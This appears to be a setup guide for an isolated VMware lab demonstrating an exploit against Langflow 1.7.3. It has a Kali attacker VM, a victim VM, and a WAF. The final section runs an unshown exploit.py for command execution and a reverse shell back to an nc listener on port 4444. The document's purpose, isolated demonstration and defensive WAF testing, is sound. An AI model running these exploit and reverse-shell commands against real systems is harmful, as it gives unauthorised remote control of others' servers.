# VM setup (compact) — VMware

Two VMs on an isolated **host-only** network. Victim = **Ubuntu Server 24.04 LTS**
(Docker host), Attacker = **Kali**. This covers tasks 0.1, 0.2 and 1.7; then hand
off to [`README.md`](README.md) + [`demo-script.md`](demo-script.md).

## 0. Resources

| VM | OS | RAM | Disk | vCPU | Why |
|----|----|-----|------|------|-----|
| Victim | Ubuntu Server 24.04 | 6–8 GB | **40 GB** (min 30) | 2 | Langflow image alone ≈ 18 GB |
| Attacker | Kali (default) | 2–4 GB | 25 GB | 2 | nc/ncat/python3 preinstalled |

> Disk math: ~18 GB Langflow + ~0.8 GB BunkerWeb + ~5 GB Ubuntu/Docker + headroom
> ≈ 27 GB used. VMware disks are **thin-provisioned** (grow on demand), so a 40 GB
> cap only consumes what's actually used — don't tick "allocate all space now".

## 1. Host-only network (VMware)

- **Workstation:** `Edit ▸ Virtual Network Editor ▸ Add Network` → pick a VMnet,
  type **Host-only**, untick "Connect a host virtual adapter" if you want it fully
  blind, DHCP optional. Note its subnet (e.g. `192.168.56.0/24`).
- **Player:** no editor — use the built-in host-only adapter (`VMnet1`).

Give **each VM two adapters**: `NAT` (temporary, for installing/pulling) + your
**Host-only** VMnet. You'll disable NAT before the demo to prove isolation.

## 2. Victim VM (Ubuntu Server)

Install Ubuntu Server (minimal, enable OpenSSH). Then, with NAT up:

```bash
# Docker Engine + compose plugin
curl -fsSL https://get.docker.com | sudo sh
sudo usermod -aG docker $USER && newgrp docker

# copy the lab onto the VM (scp from host, or git), then:
cd victim
cp .env.example .env
docker compose pull          # pulls the ~18 GB langflow image + bunkerweb (NAT on)
```

Find the host-only IP and point the lab at it:

```bash
ip -4 addr                   # e.g. 192.168.56.10 on the host-only NIC
# edit .env:
#   BIND_ADDR=192.168.56.10
#   SERVER_NAME=192.168.56.10
docker compose up -d
curl -s http://192.168.56.10:7860/api/v1/version   # confirms 1.7.3
```

## 3. Attacker VM (Kali)

Copy the `attacker/` folder over. Nothing else to install (python3 + nc are there).
Give it a host-only IP in the same subnet (e.g. `192.168.56.20`).

## 4. Isolate + verify (task 1.7)

On **both** VMs, disable the NAT adapter (VM settings ▸ Network ▸ uncheck/disconnect
NAT), leaving only host-only. Then:

```bash
# Victim: internet must FAIL (proves isolation)
ping -c2 8.8.8.8            # expect: unreachable / 100% loss

# Attacker -> victim: must WORK
curl -s http://192.168.56.10:7860/health          # 200
curl -s http://192.168.56.10:8080/api/v1/version  # 200 via BunkerWeb
```

## 5. Run the demo

From the attacker VM, use the victim's IP:

```bash
cd attacker
VICTIM=192.168.56.10
python3 exploit.py $VICTIM:7860 --mode full --cmd id --out loot   # direct, no WAF
python3 exploit.py $VICTIM:8080 --mode exec --cmd id              # through WAF
# reverse shell: listener on THIS VM, --lhost = attacker IP (192.168.56.20)
nc -lvnp 4444 &
python3 exploit.py $VICTIM:7860 --mode shell --lhost 192.168.56.20 --lport 4444
```

Full command-to-ATT&CK mapping: [`demo-script.md`](demo-script.md). WAF custom-rule
toggle and teardown: [`README.md`](README.md).

## Notes

- **Snapshot** both VMs once working — fast reset between demo runs.
- Everything was already proven on a single host (see
  [`smoke-test-results.md`](smoke-test-results.md)); only the addresses change here.
- Keep the lab on host-only; never bridge it to your real network.
